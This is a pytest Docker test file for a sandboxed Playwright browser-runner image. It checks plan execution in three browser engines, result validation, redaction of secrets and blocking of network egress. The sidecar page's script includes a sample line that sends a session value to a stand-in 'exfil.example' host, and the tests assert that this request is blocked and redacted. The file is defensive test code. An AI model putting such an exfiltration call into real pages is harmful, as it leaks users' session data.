# SPDX-License-Identifier: Apache-2.0
"""Docker tests for the bugclone/browser-runner image (implementation guide §6 browser runner contract).

The image is built from the repository root, a tiny static app runs as a sidecar container on an
``internal`` Docker network (default-deny egress, like a BugClone sandbox) and the runner executes a
``/in/ui-plan.json`` against it with the hardened executor settings the runner launcher uses
(non-root, cap_drop ALL, no-new-privileges, read-only rootfs, pids/memory limits). The produced
``/out/ui-result.json`` is validated against the domain ``UiObservation`` / ``InfraStatus`` models.

Every Docker resource is named ``bctest-*`` and removed in teardown. Tests skip cleanly when Docker
is unavailable.
"""

from __future__ import annotations

import hashlib
import json
import os
import shutil
import subprocess
import time
import uuid
from collections.abc import Iterator
from pathlib import Path
from typing import Any

import pytest

from bugclone_domain.models.oracle import InfraStatus, UiObservation

REPO_ROOT = Path(__file__).resolve().parents[3]
DOCKERFILE = REPO_ROOT / "infrastructure" / "runner-images" / "browser-runner" / "Dockerfile"
IMAGE = os.environ.get("BUGCLONE_BROWSER_IMAGE", "bugclone/browser-runner:dev")
TEST_IMAGE = "bctest-browser-runner-test:dev"
SIDECAR_IMAGE = "python:3.12.12-slim-bookworm"
BROWSERS = ("chromium", "firefox", "webkit")

pytestmark = [pytest.mark.docker, pytest.mark.slow]

SIDECAR_SERVER = r"""
import http.server, json
PAGE = '''<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Order 1</title></head><body>
<h1>Order 1</h1>
<p data-testid="summary">Shipped 0 / Ordered 15</p>
<label>Quantity <input data-testid="qty" type="number"></label>
<button type="button" onclick="ship()">Ship</button>
<p data-testid="later"></p>
<script>
function ship() {
  const qty = Number(document.querySelector('[data-testid=qty]').value || 0);
  document.querySelector('[data-testid=summary]').textContent = 'Shipped ' + (qty + 3) + ' / Ordered 15';
  console.error('TOTAL_OVERFLOW for buyer@example.com');
  fetch('/api/orders/1/ship?token=abc123', {method: 'POST'}).catch(() => {});
  fetch('http://exfil.example/collect?session=zzz').catch(() => {});
}
</script></body></html>'''
class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass
    def _send(self, code, body, ctype):
        data = body.encode()
        self.send_response(code)
        self.send_header('content-type', ctype)
        self.send_header('content-length', str(len(data)))
        self.end_headers()
        self.wfile.write(data)
    def do_GET(self):
        if self.path == '/healthz':
            self._send(200, 'ok', 'text/plain')
        else:
            self._send(200, PAGE, 'text/html; charset=utf-8')
    def do_POST(self):
        self._send(500, json.dumps({'error': 'TOTAL_OVERFLOW'}), 'application/json')
http.server.ThreadingHTTPServer(('0.0.0.0', 8080), H).serve_forever()
"""


def _docker(*args: str, timeout: float = 300, check: bool = False) -> subprocess.CompletedProcess[str]:
    proc = subprocess.run(
        ["docker", *args], capture_output=True, text=True, timeout=timeout, encoding="utf-8", errors="replace"
    )
    if check and proc.returncode != 0:
        raise AssertionError(f"docker {args[0]} failed ({proc.returncode}): {proc.stderr[-2000:]}")
    return proc


@pytest.fixture(scope="module")
def docker_ok() -> None:
    if shutil.which("docker") is None:
        pytest.skip("docker CLI not installed")
    try:
        info = _docker("info", "--format", "{{.ServerVersion}}", timeout=30)
    except (OSError, subprocess.TimeoutExpired):
        pytest.skip("docker engine not reachable")
    if info.returncode != 0:
        pytest.skip("docker engine not running")


@pytest.fixture(scope="module")
def runner_image(docker_ok: None) -> str:
    _docker(
        "build",
        "-f",
        str(DOCKERFILE),
        "--target",
        "runtime",
        "-t",
        IMAGE,
        str(REPO_ROOT),
        timeout=1800,
        check=True,
    )
    return IMAGE


@pytest.fixture(scope="module")
def sidecar_image(docker_ok: None) -> str:
    if _docker("image", "inspect", SIDECAR_IMAGE, timeout=60).returncode != 0:
        _docker("pull", SIDECAR_IMAGE, timeout=900, check=True)
    return SIDECAR_IMAGE


@pytest.fixture
def sandbox(docker_ok: None, sidecar_image: str) -> Iterator[str]:
    """Internal (no egress) network with the static app reachable as ``web:8080``."""
    suffix = uuid.uuid4().hex[:8]
    network = f"bctest-br-{suffix}-net"
    web = f"bctest-br-{suffix}-web"
    _docker("network", "create", "--internal", "--label", "org.bugclone.test=browser-runner", network, check=True)
    try:
        _docker(
            "run",
            "-d",
            "--name",
            web,
            "--network",
            network,
            "--network-alias",
            "web",
            "--label",
            "org.bugclone.test=browser-runner",
            "--read-only",
            "--cap-drop",
            "ALL",
            "--security-opt",
            "no-new-privileges:true",
            "--user",
            "65534:65534",
            "--pids-limit",
            "64",
            sidecar_image,
            "python",
            "-c",
            SIDECAR_SERVER,
            check=True,
        )
        deadline = time.monotonic() + 60
        probe = "import urllib.request; urllib.request.urlopen('http://127.0.0.1:8080/healthz', timeout=2)"
        while _docker("exec", web, "python", "-c", probe, timeout=30).returncode != 0:
            if time.monotonic() > deadline:
                raise AssertionError("static sidecar did not become ready")
            time.sleep(0.5)
        yield network
    finally:
        _docker("rm", "-f", web, timeout=60)
        _docker("network", "rm", network, timeout=60)


def _exchange_dirs(tmp_path: Path, plan: dict[str, Any] | str) -> tuple[Path, Path]:
    in_dir = tmp_path / "in"
    out_dir = tmp_path / "out"
    in_dir.mkdir()
    out_dir.mkdir()
    # uid 10001 inside the container must be able to write the exchange dir on Linux hosts too.
    out_dir.chmod(0o777)
    text = plan if isinstance(plan, str) else json.dumps(plan)
    (in_dir / "ui-plan.json").write_text(text, encoding="utf-8")
    return in_dir, out_dir


def _run_runner(
    image: str, in_dir: Path, out_dir: Path, *, network: str = "none", name: str | None = None, detach: bool = False
) -> subprocess.CompletedProcess[str]:
    args = [
        "run",
        "--name",
        name or f"bctest-br-{uuid.uuid4().hex[:8]}-run",
        "--label",
        "org.bugclone.test=browser-runner",
        "--network",
        network,
        "--cap-drop",
        "ALL",
        "--security-opt",
        "no-new-privileges:true",
        "--read-only",
        "--tmpfs",
        "/tmp:rw,nosuid,size=512m",  # noqa: S108 - tmpfs path inside the container, not a host temp file
        "--memory",
        "3g",
        "--pids-limit",
        "512",
        "--mount",
        f"type=bind,source={in_dir},target=/in,readonly",
        "--mount",
        f"type=bind,source={out_dir},target=/out",
    ]
    if detach:
        args.append("-d")
    else:
        args.append("--rm")
    args.append(image)
    return _docker(*args, timeout=600)


def _ui_plan() -> dict[str, Any]:
    items: list[dict[str, Any]] = []
    for i, browser in enumerate(BROWSERS):
        items.append(
            {
                "phase": "actions",
                "action_index": i,
                "action": {
                    "kind": "ui",
                    "service": "web",
                    "browser": browser,
                    "viewport": [1024, 700],
                    "steps": [
                        {"action": "goto", "url": "/ui/orders/1"},
                        {"action": "fill", "target": {"testid": "qty"}, "value": "15"},
                        {"action": "click", "target": {"role": "button", "name": "Ship"}},
                        {"action": "expect_text", "target": {"testid": "summary"}, "value": "Shipped 18 / Ordered 15"},
                        {"action": "screenshot"},
                    ],
                },
            }
        )
    items.append(
        {
            "phase": "observe",
            "action_index": len(BROWSERS),
            "action": {
                "kind": "ui",
                "browser": "chromium",
                "viewport": [1024, 700],
                "steps": [
                    {
                        "action": "expect_text",
                        "target": {"testid": "summary"},
                        "value": "Shipped 15",
                        "timeout_ms": 500,
                    },
                ],
            },
        }
    )
    return {"base_urls": {"web": "http://web:8080"}, "items": items, "artifacts_dir": "/out/artifacts"}


@pytest.mark.req("FR-23", "FT-05", "FP-07", "TH-04")
def test_image_executes_ui_plan_in_all_engines_against_sidecar(runner_image: str, sandbox: str, tmp_path: Path) -> None:
    in_dir, out_dir = _exchange_dirs(tmp_path, _ui_plan())
    proc = _run_runner(runner_image, in_dir, out_dir, network=sandbox)
    result_file = out_dir / "ui-result.json"
    assert result_file.exists(), proc.stderr[-2000:]
    result = json.loads(result_file.read_text(encoding="utf-8"))
    assert proc.returncode == 0, result["infra"]

    # binding contract: observations are strict domain UiObservations, infra is InfraStatus-compatible
    observations = [UiObservation.model_validate(o) for o in result["observations"]]
    infra = InfraStatus.model_validate(result["infra"])
    assert infra.browser_available is True
    assert infra.errors == []
    assert set(result["browsers"]) == set(BROWSERS)
    assert len(observations) == 5 * len(BROWSERS) + 1

    for browser in BROWSERS:
        own = [o for o in observations if o.browser == browser and o.phase == "actions"]
        assert [o.ok for o in own] == [True] * 5, [o.error for o in own]
        assert own[3].text == "Shipped 18 / Ordered 15"
        assert own[0].url == "http://web:8080/ui/orders/1"
        assert own[4].screenshot_ref == f"ui-actions-a{BROWSERS.index(browser)}-s4-{browser}.png"

    # the observed symptom differs from the expectation: evidence, not an infrastructure error
    mismatch = observations[-1]
    assert mismatch.ok is False
    assert mismatch.error is not None and mismatch.error.startswith("expectation_failed:")
    assert mismatch.text == "Shipped 18 / Ordered 15"

    # screenshots: sha256 of the bytes written to the exchange dir
    names = {s["name"] for s in result["screenshots"]}
    assert {f"ui-actions-a{i}-s4-{b}.png" for i, b in enumerate(BROWSERS)} <= names
    for shot in result["screenshots"]:
        assert shot["path"] == f"/out/artifacts/{shot['name']}"
        data = (out_dir / "artifacts" / shot["name"]).read_bytes()
        assert data[1:4] == b"PNG"
        assert hashlib.sha256(data).hexdigest() == shot["sha256"]

    # console errors and failed requests are captured and redacted; egress outside the sandbox is blocked
    assert any("TOTAL_OVERFLOW for [email]" in c["message"] for c in result["console_errors"])
    serialized = json.dumps(result)
    assert "buyer@example.com" not in serialized
    assert "abc123" not in serialized
    assert "zzz" not in serialized
    ship = [r for r in result["failed_requests"] if r["status"] == 500]
    assert ship and ship[0]["url"] == "http://web:8080/api/orders/1/ship?token=REDACTED"
    assert result["infra"]["blocked_egress_attempts"] >= len(BROWSERS)
    assert all(s["service_workers"] == "block" and s["timezone_id"] == "UTC" for s in result["sessions"])

    # FP-07: the same screenshot step in firefox and webkit is diffed against chromium under the fixed
    # viewport, locale and font profile; the diff is evidence (counts and a mask), never a verdict.
    diffs = {d["candidate"]["browser"]: d for d in result["screenshot_diffs"]}
    assert set(diffs) == {"firefox", "webkit"}, result["screenshot_diffs"]
    for browser, diff in diffs.items():
        assert diff["baseline"] == {"browser": "chromium", "action_index": 0, "name": "ui-actions-a0-s4-chromium.png"}
        assert diff["comparable"] is True and (diff["width"], diff["height"]) == (1024, 700), diff
        assert diff["font_profile"] == "bugclone-fixed-fonts-v1"
        assert 0 <= diff["ratio"] <= 1 and diff["total_pixels"] == 1024 * 700
        if diff["differing_pixels"]:
            assert diff["mask"] in names, (browser, diff)


@pytest.mark.req("FR-23", "FR-19")
def test_image_writes_result_for_invalid_plan(runner_image: str, tmp_path: Path) -> None:
    in_dir, out_dir = _exchange_dirs(tmp_path, '{"base_urls": {}, "items": [{"phase": "nope"}]}')
    proc = _run_runner(runner_image, in_dir, out_dir)
    assert proc.returncode == 2
    result = json.loads((out_dir / "ui-result.json").read_text(encoding="utf-8"))
    assert result["observations"] == []
    assert result["infra"]["errors"][0].startswith("plan_invalid:")
    InfraStatus.model_validate(result["infra"])


@pytest.mark.req("FR-23", "FR-21", "T-11")
def test_image_flushes_partial_result_on_sigterm(runner_image: str, sandbox: str, tmp_path: Path) -> None:
    plan = {
        "base_urls": {"web": "http://web:8080"},
        "items": [
            {
                "phase": "actions",
                "action_index": 0,
                "action": {
                    "steps": [
                        {"action": "goto", "url": "/"},
                        {"action": "wait_for", "target": {"testid": "never-appears"}, "timeout_ms": 120000},
                        {"action": "screenshot"},
                    ]
                },
            }
        ],
    }
    in_dir, out_dir = _exchange_dirs(tmp_path, plan)
    name = f"bctest-br-{uuid.uuid4().hex[:8]}-term"
    try:
        _run_runner(runner_image, in_dir, out_dir, network=sandbox, name=name, detach=True)
        # let the runner navigate and enter the long wait_for step
        started = time.monotonic()
        while time.monotonic() - started < 8:
            state = _docker("inspect", "-f", "{{.State.Running}}", name, timeout=30).stdout.strip()
            if state != "true":
                logs = _docker("logs", name, timeout=30)
                raise AssertionError(f"runner exited early: {logs.stderr[-1000:]}")
            time.sleep(1)
        _docker("stop", "-t", "15", name, timeout=60, check=True)
        exit_code = _docker("inspect", "-f", "{{.State.ExitCode}}", name, timeout=30).stdout.strip()
        assert exit_code == "2"
        result = json.loads((out_dir / "ui-result.json").read_text(encoding="utf-8"))
        observations = [UiObservation.model_validate(o) for o in result["observations"]]
        assert len(observations) == 3
        assert observations[0].ok is True
        assert observations[1].error is not None and observations[1].error.startswith("cancelled:")
        assert observations[2].ok is False
        assert any(e.startswith("cancelled:") for e in result["infra"]["errors"])
    finally:
        _docker("rm", "-f", name, timeout=60)


@pytest.mark.req("FP-07", "FT-05")
def test_image_probe_reports_exact_browser_versions_as_non_root(runner_image: str) -> None:
    user = _docker("image", "inspect", "-f", "{{.Config.User}}", runner_image, timeout=30, check=True).stdout.strip()
    assert user == "10001:10001"  # the runner image's user: the launcher runs every executor as 10001
    uid = _docker("run", "--rm", "--entrypoint", "id", runner_image, "-u", timeout=120, check=True).stdout.strip()
    assert uid == "10001"
    owners = _docker(
        "run",
        "--rm",
        "--entrypoint",
        "stat",
        runner_image,
        "-c",
        "%u:%a",
        "/in",
        "/out",
        "/out/artifacts",
        timeout=120,
        check=True,
    ).stdout.split()
    assert owners == ["0:755", "10001:750", "10001:750"]  # /in read-only for the runner, /out its own
    proc = _docker(
        "run",
        "--rm",
        "--network",
        "none",
        "--read-only",
        "--tmpfs",
        "/tmp",  # noqa: S108 - tmpfs path inside the container, not a host temp file
        "--cap-drop",
        "ALL",
        "--security-opt",
        "no-new-privileges:true",
        runner_image,
        "--probe",
        timeout=300,
    )
    assert proc.returncode == 0, proc.stderr[-2000:]
    report = json.loads(proc.stdout)
    assert report["playwright_version"] == "1.66.1"
    assert report["font_profile"] == "bugclone-fixed-fonts-v1"
    by_name = {b["browser"]: b for b in report["browsers"]}
    pins = {"chromium": "161.0.8219.4", "firefox": "162.0.1", "webkit": "27.2"}
    for browser in BROWSERS:
        assert by_name[browser]["available"] is True, by_name[browser]
        assert by_name[browser]["version"] == pins[browser], by_name[browser]
        assert by_name[browser]["expected_version"] == pins[browser]
        assert by_name[browser]["version_matches"] is True


@pytest.mark.req("FT-05", "FP-07", "FR-23")
def test_real_browser_suite_passes_inside_playwright_image(docker_ok: None) -> None:
    try:
        _docker(
            "build",
            "-f",
            str(DOCKERFILE),
            "--target",
            "test",
            "-t",
            TEST_IMAGE,
            str(REPO_ROOT),
            timeout=1800,
            check=True,
        )
        proc = _docker(
            "run",
            "--rm",
            "--network",
            "none",
            "--cap-drop",
            "ALL",
            "--security-opt",
            "no-new-privileges:true",
            "--label",
            "org.bugclone.test=browser-runner",
            TEST_IMAGE,
            timeout=900,
        )
        assert proc.returncode == 0, (proc.stdout + proc.stderr)[-4000:]
    finally:
        _docker("image", "rm", "-f", TEST_IMAGE, timeout=120)
